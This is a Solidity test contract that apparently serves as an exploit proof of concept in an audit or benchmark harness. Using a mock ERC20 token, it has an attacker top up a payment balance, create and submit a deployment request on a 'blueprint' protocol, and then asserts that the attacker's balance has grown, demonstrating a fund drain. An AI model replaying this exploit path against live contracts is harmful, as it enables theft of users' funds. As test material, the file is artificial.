// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9107_L10_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_front_run", 1);

        address attacker = address(0xA77AC);
        _attacker(attacker);
        _victim(address(0xBEEF));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Admin configures payment token
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Attacker funds, approves, and creates a userTopUpMp entry
        mockToken.mint(attacker, 1000e18);
        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.userTopUp(address(mockToken), 1);
        vm.stopPrank();

        // Attacker creates project + deployment request and submits it
        vm.startPrank(attacker);
        bytes32 pid = bytes32(uint256(0x1234));
        bytes32 reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "http://server");
        blueprint.submitDeploymentRequest(pid, reqId);
        vm.stopPrank();

        // Assert inflated balance was converted into a fund drain
        uint256 bal = mockToken.balanceOf(attacker);
        assertGt(bal, 1000e18, "no drain occurred via deployment lifecycle");
    }
}
